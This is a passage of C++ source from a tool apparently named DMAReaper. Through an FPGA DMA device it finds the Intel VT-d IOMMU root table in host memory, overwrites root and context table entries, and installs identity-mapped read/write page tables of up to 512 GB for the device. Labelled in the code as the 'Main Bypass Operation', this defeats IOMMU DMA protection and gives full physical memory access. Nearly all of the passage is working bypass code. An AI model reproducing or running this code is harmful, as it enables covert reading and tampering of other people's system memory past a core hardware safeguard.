            LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
            return true;
        }

        // Not our device - restore RTE
        WriteRootTableEntry(rootTableBase, (uint8_t)bus, originalRte);
        InvalidateVtdCaches(mmioBase);
        Sleep(30);

        INTEL_ROOT_TABLE_ENTRY restoredRte;
        bool restoreOk = ReadRootTableEntry(rootTableBase, (uint8_t)bus, restoredRte) &&
                         (restoredRte.lo == originalRte.lo);
        bool canReadAfterRestore = ReadBytes(TEST_ADDR, sizeof(testData), testData);

        if (!restoreOk || !canReadAfterRestore) {
            LogVerbose("no (restore issue: rte=%d, dma=%d)\n", restoreOk, canReadAfterRestore);
        } else {
            LogVerbose("no\n");
        }
    }

    LcSetOption(m_hLC, LC_OPT_FPGA_RETRY_ON_ERROR, prevRetry);
    LogVerbose("\n[-] DMA device not found after scanning all buses\n");
    return false;

    } catch (const std::exception& e) {
        LogVerbose("\n[!] FATAL: Unhandled exception in AutoDetect: %s\n", e.what());
        LogVerbose("[!] This likely means IOMMU MMIO registers are not accessible via DMA.\n");
        LogUI("[-] 错误：没发现关键数据\n");
        return false;
    }
}

//-----------------------------------------------------------------------------
// Physical Memory Allocation
//-----------------------------------------------------------------------------

/**
 * @brief Find unused physical memory for page tables and context table
 *
 * Searches high memory (4GB+) and near top of RAM for regions that are
 * all-zero or all-FF (likely unused/unmapped). Falls back to 75% of RAM.
 */
uint64_t DMAReaper::FindUnusedPhysicalMemory() {
    LogVerbose("[*] Searching for unused physical memory region...\n");

    const uint64_t REGION_SIZE = 0x200000;  // 2MB

    uint64_t ramSizeBytes = m_config.ramSizeGB * (1ULL << 30);
    if (ramSizeBytes < (4ULL << 30)) {
        ramSizeBytes = 16ULL << 30;
    }

    // Strategy 1: High memory (4GB to RAM_SIZE - 1GB)
    uint64_t highStart = 4ULL << 30;
    uint64_t highEnd = ramSizeBytes - (1ULL << 30);

    LogVerbose("[*] Searching high memory (0x%llX - 0x%llX)...\n", highStart, highEnd);

    for (uint64_t addr = highStart; addr < highEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Strategy 2: Near top of RAM
    uint64_t topStart = ramSizeBytes - (512ULL << 20);
    uint64_t topEnd = ramSizeBytes - (256ULL << 20);

    LogVerbose("[*] Searching near top of RAM (0x%llX - 0x%llX)...\n", topStart, topEnd);

    for (uint64_t addr = topStart; addr < topEnd; addr += REGION_SIZE) {
        bool regionFree = true;

        for (uint64_t offset = 0; offset < REGION_SIZE && regionFree; offset += 0x40000) {
            uint64_t checkAddr = addr + offset;
            uint8_t sample[64];

            if (!ReadBytes(checkAddr, sizeof(sample), sample)) {
                regionFree = false;
                break;
            }

            bool allZero = true;
            bool allFF = true;
            for (size_t i = 0; i < sizeof(sample); i++) {
                if (sample[i] != 0x00) allZero = false;
                if (sample[i] != 0xFF) allFF = false;
            }

            if (!allZero && !allFF) {
                regionFree = false;
            }
        }

        if (regionFree) {
            LogVerbose("[+] Found unused region at 0x%016llX (size: 0x%llX)\n", addr, REGION_SIZE);
            return addr;
        }
    }

    // Fallback: 75% of RAM
    uint64_t fallbackAddr = (ramSizeBytes * 3) / 4;
    fallbackAddr &= ~(REGION_SIZE - 1);

    LogVerbose("[!] No clearly unused region found, using fallback: 0x%016llX\n", fallbackAddr);
    return fallbackAddr;
}

//-----------------------------------------------------------------------------
// Intel VT-d Table Operations
//-----------------------------------------------------------------------------

bool DMAReaper::ReadRootTableEntry(uint64_t rootTableBase, uint8_t bus, INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return ReadBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (uint8_t*)&rte);
}

bool DMAReaper::WriteRootTableEntry(uint64_t rootTableBase, uint8_t bus, const INTEL_ROOT_TABLE_ENTRY& rte) {
    uint64_t rteAddr = rootTableBase + (bus * sizeof(INTEL_ROOT_TABLE_ENTRY));
    return WriteBytes(rteAddr, sizeof(INTEL_ROOT_TABLE_ENTRY), (const uint8_t*)&rte);
}

bool DMAReaper::ReadContextTableEntry(uint64_t contextTableBase, uint8_t devfn, INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return ReadBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (uint8_t*)&cte);
}

bool DMAReaper::WriteContextTableEntry(uint64_t contextTableBase, uint8_t devfn, const INTEL_CONTEXT_TABLE_ENTRY& cte) {
    uint64_t cteAddr = contextTableBase + (devfn * sizeof(INTEL_CONTEXT_TABLE_ENTRY));
    return WriteBytes(cteAddr, sizeof(INTEL_CONTEXT_TABLE_ENTRY), (const uint8_t*)&cte);
}

//-----------------------------------------------------------------------------
// Identity-Mapped Page Tables
//-----------------------------------------------------------------------------

/**
 * @brief Build 4-level identity-mapped page tables (PML4 → PDPT → PD)
 *
 * Uses 2MB large pages for efficiency. Maps configurable RAM size (default 64GB).
 *
 * Intel VT-d PTE format:
 * - Bit 0: Read
 * - Bit 1: Write
 * - Bit 7: SuperPage (1 = large page)
 *
 * @return PML4 address (page table root)
 */
uint64_t DMAReaper::BuildIdentityPageTables(uint64_t baseAddr) {
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;

    LogVerbose("[*] Building Intel identity-mapped page tables at 0x%016llX\n", baseAddr);
    LogVerbose("    Target RAM size: %d GB\n", numGbToMap);

    const uint64_t PAGE_SIZE_LOCAL = 0x1000;
    const uint64_t LARGE_PAGE_SIZE = 0x200000;  // 2MB

    const uint64_t PERM_BITS = 0x3;              // R + W
    const uint64_t LARGE_PAGE_BIT = (1ULL << 7);

    uint64_t pml4Addr = baseAddr;
    uint64_t pdptAddr = baseAddr + PAGE_SIZE_LOCAL;
    uint64_t pdBaseAddr = baseAddr + (2 * PAGE_SIZE_LOCAL);

    // PML4 (single entry pointing to PDPT)
    LogVerbose("[*] Writing PML4 table...\n");
    uint8_t pml4[0x1000] = {0};
    uint64_t* pml4Entries = (uint64_t*)pml4;
    pml4Entries[0] = pdptAddr | PERM_BITS;
    if (!WriteBytes(pml4Addr, 0x1000, pml4)) {
        LogVerbose("[-] Failed to write PML4\n");
        return 0;
    }

    // PDPT (one entry per GB)
    LogVerbose("[*] Writing PDPT table (%d entries)...\n", numGbToMap);
    uint8_t pdpt[0x1000] = {0};
    uint64_t* pdptEntries = (uint64_t*)pdpt;
    for (int i = 0; i < numGbToMap; i++) {
        pdptEntries[i] = (pdBaseAddr + (i * PAGE_SIZE_LOCAL)) | PERM_BITS;
    }
    if (!WriteBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("[-] Failed to write PDPT\n");
        return 0;
    }

    // PD tables (512 × 2MB pages per PD)
    LogVerbose("[*] Writing %d PD tables...\n", numGbToMap);
    for (int pdIndex = 0; pdIndex < numGbToMap; pdIndex++) {
        uint8_t pd[0x1000] = {0};
        uint64_t* pdEntries = (uint64_t*)pd;
        for (int i = 0; i < 512; i++) {
            uint64_t physAddr = ((uint64_t)pdIndex * 512 + i) * LARGE_PAGE_SIZE;
            pdEntries[i] = physAddr | PERM_BITS | LARGE_PAGE_BIT;
        }
        if (!WriteBytes(pdBaseAddr + (pdIndex * PAGE_SIZE_LOCAL), 0x1000, pd)) {
            LogVerbose("[-] Failed to write PD[%d]\n", pdIndex);
            return 0;
        }
    }

    LogVerbose("[+] Intel page tables built: %d GB identity mapping\n", numGbToMap);
    return pml4Addr;
}

//-----------------------------------------------------------------------------
// Preemptive Protection (Main Bypass Operation)
//-----------------------------------------------------------------------------

/**
 * @brief Apply identity-mapped page tables to the FPGA device
 *
 * Steps:
 * 1. Read IOMMU capabilities (for invalidation method selection)
 * 2. Locate Root Table (via MMIO or RAM scanner)
 * 3. Read current RTE/CTE (for logging)
 * 4. Allocate memory for page tables + context table
 * 5. Validate SAGAW (48-bit support check)
 * 6. Build identity-mapped page tables
 * 7. Create Context Table Entry with Present=1, TT=1, AGAW=2
 * 8. Write new Root Table Entry
 * 9. Invalidate IOMMU caches (critical!)
 * 10. Verify RTE/CTE written correctly
 *
 * @return true if RTE verified successfully
 */
bool DMAReaper::PreemptiveProtect(uint64_t mmioBase, uint16_t deviceId) {
    LogUI("[*] 处理中...\n");
    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection\n");
    LogVerbose("============================================================\n");
    LogVerbose("  MMIO Base: 0x%016llX\n", mmioBase);
    LogVerbose("  Device ID: 0x%04X\n", deviceId);
    LogVerbose("============================================================\n\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    LogVerbose("[*] Target: Bus %02X, Dev %02X, Func %X (devfn=0x%02X)\n\n", bus, dev, func, devfn);

    try {

    LogVerbose("[*] Step 1: Reading IOMMU capabilities...\n");
    if (!m_capsRead) {
        if (!ReadIommuCapabilities(mmioBase)) {
            LogVerbose("[!] Failed to read IOMMU capabilities - will attempt raw invalidation later\n");
        }
    } else {
        LogVerbose("[+] IOMMU capabilities already cached (TE=%s, QI=%s, RWBF=%s)\n",
                   m_translationEnabled ? "on" : "off",
                   m_qiEnabled ? "on" : "off",
                   m_rwbfRequired ? "yes" : "no");
    }

    if (m_capsRead && !m_translationEnabled) {
        LogVerbose("[!] VT-d translation is DISABLED (GSTS.TES=0)\n");
        LogVerbose("[!] Page table modifications may have no effect.\n");
    }

    if (m_capsRead) {
        LogVerbose("[*] Invalidation method: %s\n\n",
                   m_qiEnabled ? "Queued Invalidation (QI)" : "Register-based (CCMD+IOTLB)");
    }

    LogVerbose("[*] Step 2: Locating Root Table Base...\n");
    uint64_t rootTableBase = GetRootTableBase(mmioBase);
    if (rootTableBase == 0) {
        LogVerbose("[!] MMIO read failed, falling back to RAM scanner...\n");
        rootTableBase = ScanForRootTable();
        if (rootTableBase == 0) {
            LogVerbose("[-] Root Table not found via MMIO or RAM scan\n");
            return false;
        }
    }
    LogVerbose("[+] Root Table Base: 0x%016llX\n\n", rootTableBase);

    //-------------------------------------------------------------------------
    // Step 2b: Check if already configured
    //-------------------------------------------------------------------------
    LogVerbose("[*] Step 2b: Checking current state...\n");
    if (IsAlreadyConfigured(rootTableBase, deviceId, mmioBase)) {
        LogUI("[+] 设备已配置!\n");
        return true;
    }
    LogVerbose("\n");

    LogVerbose("[*] Step 3: Reading Root Table Entry for bus %02X...\n", bus);
    INTEL_ROOT_TABLE_ENTRY currentRte;
    if (!ReadRootTableEntry(rootTableBase, bus, currentRte)) {
        LogVerbose("[-] Failed to read Root Table Entry for bus %02X\n", bus);
        return false;
    }

    bool rtePresent = currentRte.IsPresent();
    uint64_t contextTableBase = currentRte.GetContextTablePtr();

    LogVerbose("[+] Current RTE: lo=0x%016llX, hi=0x%016llX\n", currentRte.lo, currentRte.hi);
    LogVerbose("    Present=%s, ContextTable=0x%016llX\n\n",
          rtePresent ? "YES" : "NO", contextTableBase);

    if (rtePresent && contextTableBase != 0) {
        INTEL_CONTEXT_TABLE_ENTRY currentCte;
        if (ReadContextTableEntry(contextTableBase, devfn, currentCte)) {
            LogVerbose("    Current CTE[%02X]: lo=0x%016llX, hi=0x%016llX\n",
                       devfn, currentCte.lo, currentCte.hi);
            LogVerbose("    Present=%s, Type=%d, PageTable=0x%016llX, AGAW=%d, DomainID=%u\n\n",
                       currentCte.IsPresent() ? "YES" : "NO",
                       currentCte.GetTranslationType(),
                       currentCte.GetPageTablePtr(),
                       currentCte.GetAddressWidth(),
                       currentCte.GetDomainId());
        }
    }

    LogVerbose("[*] Step 4: Finding memory for page tables and context table...\n");
    uint64_t tableMemory = FindUnusedPhysicalMemory();
    if (tableMemory == 0) {
        LogVerbose("[-] Failed to find unused physical memory region\n");
        return false;
    }

    uint64_t pageTableBase = tableMemory;
    uint64_t newContextTableBase = tableMemory + 0x50000;
    LogVerbose("[+] Page table region: 0x%016llX\n", pageTableBase);
    LogVerbose("[+] Context table at:  0x%016llX\n\n", newContextTableBase);

    LogVerbose("[*] Step 5: Validating SAGAW...\n");
    if (m_capsRead) {
        uint32_t sagaw = INTEL_VTD_CAP::SAGAW(m_capReg);
        if (!(sagaw & 0x04)) {
            LogVerbose("[!] WARNING: SAGAW=0x%X does not support 48-bit addressing!\n", sagaw);
            LogVerbose("[!] Supported widths:");
            if (sagaw & 0x02) LogVerbose(" 39-bit");
            if (sagaw & 0x01) LogVerbose(" 30-bit");
            if (sagaw & 0x08) LogVerbose(" 57-bit");
            LogVerbose("\n");
        } else {
            LogVerbose("[+] SAGAW=0x%X - 48-bit addressing supported\n\n", sagaw);
        }
    } else {
        LogVerbose("[!] Capabilities not available, assuming 48-bit SAGAW\n\n");
    }

    LogVerbose("[*] Step 6: Building identity-mapped page tables...\n");
    uint64_t pageTableRoot = BuildIdentityPageTables(pageTableBase);
    if (pageTableRoot == 0) {
        LogVerbose("[-] Failed to build identity-mapped page tables\n");
        return false;
    }
    LogVerbose("[+] Page table root (PML4): 0x%016llX\n\n", pageTableRoot);

    LogUI("[*] 正在配置...\n");
    LogVerbose("[*] Step 7: Creating Context Table Entry for devfn=0x%02X...\n", devfn);

    uint8_t contextTable[0x1000] = {0};
    INTEL_CONTEXT_TABLE_ENTRY* ctePtr = (INTEL_CONTEXT_TABLE_ENTRY*)contextTable + devfn;

    ctePtr->lo = 0x1 |                                    // Present
                 (1ULL << 2) |                            // Translation Type = 1
                 (pageTableRoot & 0x000FFFFFFFFFF000ULL); // Page Table Pointer
    ctePtr->hi = 0x2 |                                    // AGAW = 2 (48-bit)
                 (1ULL << 8);                             // Domain ID = 1

    LogVerbose("    CTE.lo = 0x%016llX (Present, TT=1, PTP=0x%016llX)\n",
               ctePtr->lo, pageTableRoot);
    LogVerbose("    CTE.hi = 0x%016llX (AGAW=2/48-bit, DomainID=1)\n", ctePtr->hi);

    if (!WriteBytes(newContextTableBase, 0x1000, contextTable)) {
        LogVerbose("[-] Failed to write Context Table at 0x%016llX\n", newContextTableBase);
        return false;
    }
    LogVerbose("[+] Context Table written at: 0x%016llX\n\n", newContextTableBase);

    LogVerbose("[*] Step 8: Writing new Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY newRte;
    newRte.lo = 0x1 | (newContextTableBase & 0x000FFFFFFFFFF000ULL);
    newRte.hi = 0;

    LogVerbose("    RTE.lo = 0x%016llX (Present, CTP=0x%016llX)\n",
               newRte.lo, newContextTableBase);

    if (!WriteRootTableEntry(rootTableBase, bus, newRte)) {
        LogVerbose("[-] Failed to write Root Table Entry for bus %02X\n", bus);
        return false;
    }

    LogVerbose("    Reinforcing RTE write (10 iterations)...\n");
    for (int i = 0; i < 10; i++) {
        WriteRootTableEntry(rootTableBase, bus, newRte);
        Sleep(5);
    }
    LogVerbose("[+] Root Table Entry written and reinforced\n\n");

    LogUI("[*] 最后一步操作...\n");
    LogVerbose("[*] Step 9: Invalidating VT-d caches (context-cache + IOTLB)...\n");
    LogVerbose("    This forces the IOMMU to re-read the Root/Context table entries\n");
    LogVerbose("    and re-translate using our new identity-mapped page tables.\n");

    bool invalidateOk = InvalidateVtdCaches(mmioBase);
    if (!invalidateOk) {
        LogVerbose("[!] Cache invalidation may have failed - IOMMU might not see new entries\n");
    } else {
        LogVerbose("[+] VT-d caches invalidated successfully\n\n");
    }

    Sleep(50);

    LogVerbose("[*] Step 10: Verifying Root Table Entry...\n");
    INTEL_ROOT_TABLE_ENTRY verifyRte;
    bool verified = false;
    if (ReadRootTableEntry(rootTableBase, bus, verifyRte)) {
        LogVerbose("    Read-back RTE: lo=0x%016llX, hi=0x%016llX\n", verifyRte.lo, verifyRte.hi);
        if (verifyRte.IsPresent() && verifyRte.GetContextTablePtr() == newContextTableBase) {
            LogVerbose("[+] Root Table Entry verification PASSED\n");
            verified = true;

            INTEL_CONTEXT_TABLE_ENTRY verifyCte;
            if (ReadContextTableEntry(newContextTableBase, devfn, verifyCte)) {
                LogVerbose("    Read-back CTE: lo=0x%016llX, hi=0x%016llX\n",
                           verifyCte.lo, verifyCte.hi);
                if (verifyCte.IsPresent() && verifyCte.GetPageTablePtr() == pageTableRoot) {
                    LogVerbose("[+] Context Table Entry verification PASSED\n");
                } else {
                    LogVerbose("[!] WARNING: Context Table Entry mismatch\n");
                    LogVerbose("    Expected: Present=1, PTP=0x%016llX\n", pageTableRoot);
                    LogVerbose("    Got:      Present=%d, PTP=0x%016llX\n",
                               verifyCte.IsPresent(), verifyCte.GetPageTablePtr());
                }
            }
        } else {
            LogVerbose("[!] WARNING: Root Table Entry values unexpected\n");
            LogVerbose("    Expected: Present=1, CTP=0x%016llX\n", newContextTableBase);
            LogVerbose("    Got:      Present=%d, CTP=0x%016llX\n",
                       verifyRte.IsPresent(), verifyRte.GetContextTablePtr());
        }
    } else {
        LogVerbose("[-] Failed to read back Root Table Entry for verification\n");
    }

    LogVerbose("\n============================================================\n");
    LogVerbose("  Intel VT-d Preemptive Protection Complete\n");
    LogVerbose("============================================================\n");
    LogVerbose("  RTE Verified:      %s\n", verified ? "YES" : "NO");
    LogVerbose("  Cache Invalidated: %s\n", invalidateOk ? "YES" : "UNCERTAIN");
    LogVerbose("  Translation:       %s\n", m_translationEnabled ? "ACTIVE" : "INACTIVE");
    LogVerbose("============================================================\n\n");

    if (verified) {
        LogUI("[+] 操作成功\n");
    } else {
        LogUI("[-] 操作结束\n");
    }

    return verified;

    } catch (const std::exception& e) {
        LogVerbose("\n[!] FATAL: Unhandled exception in PreemptiveProtect: %s\n", e.what());
        LogVerbose("[!] This likely means IOMMU MMIO registers are not accessible via DMA.\n");
        return false;
    }
}

//-----------------------------------------------------------------------------
// Verification Helpers
//-----------------------------------------------------------------------------

bool DMAReaper::VerifyPageTables(uint64_t pageTableRoot, int numGbToMap) {
    LogVerbose("[*] Verifying page tables...\n");

    // Read PML4
    uint8_t pml4[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4)) {
        LogVerbose("    [-] Cannot read PML4 at 0x%016llX\n", pageTableRoot);
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4;
    if (!(pml4Entries[0] & 0x1)) {
        LogVerbose("    [-] PML4[0] not present\n");
        return false;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;

    // Read PDPT
    uint8_t pdpt[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdpt)) {
        LogVerbose("    [-] Cannot read PDPT at 0x%016llX\n", pdptAddr);
        return false;
    }

    uint64_t* pdptEntries = (uint64_t*)pdpt;

    // Verify expected number of PDPT entries are present and writable
    int validEntries = 0;
    for (int i = 0; i < numGbToMap && i < 512; i++) {
        uint64_t entry = pdptEntries[i];
        if ((entry & 0x3) == 0x3) {  // Present + Writable
            validEntries++;
        }
    }

    if (validEntries != numGbToMap) {
        LogVerbose("    [-] PDPT has %d valid entries, expected %d\n", validEntries, numGbToMap);
        return false;
    }

    LogVerbose("    [+] Page tables valid (PML4 + PDPT with %d GB)\n", numGbToMap);
    return true;
}

bool DMAReaper::IsAlreadyConfigured(uint64_t rootTableBase, uint16_t deviceId, uint64_t mmioBase) {
    LogVerbose("[*] Checking if already configured...\n");

    uint8_t bus = (deviceId >> 8) & 0xFF;
    uint8_t dev = (deviceId >> 3) & 0x1F;
    uint8_t func = deviceId & 0x07;
    uint8_t devfn = (dev << 3) | func;

    // Read current RTE
    INTEL_ROOT_TABLE_ENTRY rte;
    if (!ReadRootTableEntry(rootTableBase, bus, rte)) {
        LogVerbose("    Cannot read RTE\n");
        return false;
    }

    // Check if RTE is present
    if (!rte.IsPresent()) {
        LogVerbose("    RTE not present\n");
        return false;
    }

    uint64_t contextTableBase = rte.GetContextTablePtr();
    LogVerbose("    RTE Present, CTP=0x%016llX\n", contextTableBase);

    // Read current CTE
    INTEL_CONTEXT_TABLE_ENTRY cte;
    if (!ReadContextTableEntry(contextTableBase, devfn, cte)) {
        LogVerbose("    Cannot read CTE\n");
        return false;
    }

    // Check CTE fields
    bool present = cte.IsPresent();
    int translationType = cte.GetTranslationType();
    int agaw = cte.GetAddressWidth();
    uint64_t pageTablePtr = cte.GetPageTablePtr();

    LogVerbose("    Current CTE: Present=%d, TT=%d, AGAW=%d\n", present, translationType, agaw);
    LogVerbose("    Page Table: 0x%016llX\n", pageTablePtr);

    // Expected configuration: Present=1, TT=1, AGAW=2 (48-bit)
    if (!present || translationType != 1 || agaw != 2) {
        LogVerbose("    Not configured yet\n");
        return false;
    }

    // Page table pointer must be non-zero
    if (pageTablePtr == 0) {
        LogVerbose("    Page table pointer is NULL\n");
        return false;
    }

    // Verify page tables at that location are valid
    int numGbToMap = (int)m_config.ramSizeGB;
    if (numGbToMap <= 0) numGbToMap = 64;
    if (numGbToMap > 512) numGbToMap = 512;

    if (!VerifyPageTables(pageTablePtr, numGbToMap)) {
        LogVerbose("    Page tables invalid\n");
        return false;
    }

    LogVerbose("[+] Already configured correctly\n");
    return true;
}

//-----------------------------------------------------------------------------
// Diagnostic Scan
//-----------------------------------------------------------------------------

bool DMAReaper::AnalyzePageTableRanges(uint64_t pageTableRoot, int level) {
    if (pageTableRoot == 0) {
        LogVerbose("  No page table - pass-through mode\n");
        return true;
    }

    uint8_t pml4Data[0x1000];
    if (!ReadBytes(pageTableRoot, 0x1000, pml4Data)) {
        LogVerbose("  [-] Failed to read PML4\n");
        return false;
    }

    uint64_t* pml4Entries = (uint64_t*)pml4Data;
    if (!(pml4Entries[0] & 0x1)) {
        LogVerbose("  BLOCKED: All memory (PML4[0] not present)\n");
        return true;
    }

    uint64_t pdptAddr = pml4Entries[0] & 0x000FFFFFFFFFF000ULL;
    uint8_t pdptData[0x1000];
    if (!ReadBytes(pdptAddr, 0x1000, pdptData)) {
        LogVerbose("  [-] Failed to read PDPT\n");
        return false;
    }

    uint64_t ramGigabytes = m_config.ramSizeGB;
    if (ramGigabytes == 0 || ramGigabytes > 512) ramGigabytes = 64;

    uint64_t allowedGB = 0, blockedGB = 0;
    uint64_t* pdptEntries = (uint64_t*)pdptData;
    for (uint64_t gb = 0; gb < ramGigabytes; gb++) {
        if (pdptEntries[gb] & 0x1) {
            allowedGB++;
        } else {
            blockedGB++;
        }
    }

    LogVerbose("  ALLOWED: %llu GB, BLOCKED: %llu GB\n", allowedGB, blockedGB);
    return true;
}

bool DMAReaper::ScanRootTable(uint64_t rootTableBase) {
    LogVerbose("Scanning for PROTECTED devices (Intel VT-d, Bus 0-10)...\n\n");

    int protectedDevices = 0;
    std::set<uint64_t> seenPageTableRoots;

    struct ProtectedDevice {
        uint8_t bus, dev, func;
        int translationType;
        uint64_t pageTableRoot;
    };
    std::vector<ProtectedDevice> protectedList;

    for (uint8_t bus = 0; bus <= 10; bus++) {
        INTEL_ROOT_TABLE_ENTRY rte;
        if (!ReadRootTableEntry(rootTableBase, bus, rte)) {
            continue;
        }

        if (!rte.IsPresent()) continue;

        uint64_t ctxBase = rte.GetContextTablePtr();
        if (ctxBase == 0) continue;

        for (uint16_t devfn = 0; devfn < 256; devfn++) {
            INTEL_CONTEXT_TABLE_ENTRY cte;
            if (!ReadContextTableEntry(ctxBase, (uint8_t)devfn, cte)) {
                continue;
            }

            if (!cte.IsPresent()) continue;

            int translationType = cte.GetTranslationType();
            uint64_t pageTableRoot = cte.GetPageTablePtr();

            if (translationType == 1 && pageTableRoot != 0) {
                ProtectedDevice pd;
                pd.bus = bus;
                pd.dev = (devfn >> 3) & 0x1F;
                pd.func = devfn & 0x07;
                pd.translationType = translationType;
                pd.pageTableRoot = pageTableRoot;

                protectedList.push_back(pd);
                protectedDevices++;
            }
        }
    }

    if (protectedDevices == 0) {
        LogVerbose("[+] No protected devices found - all devices have passthrough access!\n");
        return true;
    }

    LogVerbose("============================================================\n");
    LogVerbose("  Found %d PROTECTED devices:\n", protectedDevices);
    LogVerbose("============================================================\n\n");

    for (const auto& pd : protectedList) {
        LogVerbose("%02X:%02X.%X     Type=%d     0x%016llX\n",
              pd.bus, pd.dev, pd.func, pd.translationType, pd.pageTableRoot);
    }

    for (const auto& pd : protectedList) {
        if (seenPageTableRoots.find(pd.pageTableRoot) != seenPageTableRoots.end()) {
            continue;
        }
        seenPageTableRoots.insert(pd.pageTableRoot);

        LogVerbose("\n  Page Table 0x%016llX\n", pd.pageTableRoot);
        AnalyzePageTableRanges(pd.pageTableRoot, 4);
    }

    return true;
}

bool DMAReaper::DiagnosticScan(uint64_t mmioBase, uint16_t targetDeviceId) {
    LogVerbose("============================================================\n");
    LogVerbose("  Intel DIAGNOSTIC MODE - Read Only Scan\n");
    LogVerbose("============================================================\n\n");

    try {
        uint64_t rootTableBase = GetRootTableBase(mmioBase);
        if (rootTableBase == 0) {
            LogVerbose("[!] MMIO read failed, falling back to RAM scanner...\n");
            rootTableBase = ScanForRootTable();
            if (rootTableBase == 0) {
                LogVerbose("[-] Root Table not found via MMIO or RAM scan\n");
                return false;
            }
        }
        LogVerbose("    Root Table Base: 0x%016llX\n", rootTableBase);

        uint8_t bus = (targetDeviceId >> 8) & 0xFF;
        uint8_t dev = (targetDeviceId >> 3) & 0x1F;
        uint8_t func = targetDeviceId & 0x07;
        uint8_t devfn = (dev << 3) | func;

        LogVerbose("    Target: Bus %02X, Dev %02X, Func %X\n", bus, dev, func);

        INTEL_ROOT_TABLE_ENTRY rte;
        if (ReadRootTableEntry(rootTableBase, bus, rte)) {
            LogVerbose("    RTE Present: %s, ContextTable: 0x%016llX\n",
                      rte.IsPresent() ? "YES" : "NO", rte.GetContextTablePtr());

            if (rte.IsPresent()) {
                uint64_t ctxBase = rte.GetContextTablePtr();
                INTEL_CONTEXT_TABLE_ENTRY cte;
                if (ReadContextTableEntry(ctxBase, devfn, cte)) {
                    LogVerbose("    CTE Present: %s, Type: %d, PageTable: 0x%016llX\n",
                              cte.IsPresent() ? "YES" : "NO",
                              cte.GetTranslationType(),
                              cte.GetPageTablePtr());

                    if (cte.IsPresent() && cte.GetTranslationType() == 1) {
                        AnalyzePageTableRanges(cte.GetPageTablePtr(), 4);
                    }
                }
            }
        }

        LogVerbose("\n");
        ScanRootTable(rootTableBase);

        return true;
    } catch (const std::exception& e) {
        LogVerbose("[-] Error during diagnostic scan: %s\n", e.what());
        return false;
    }
}
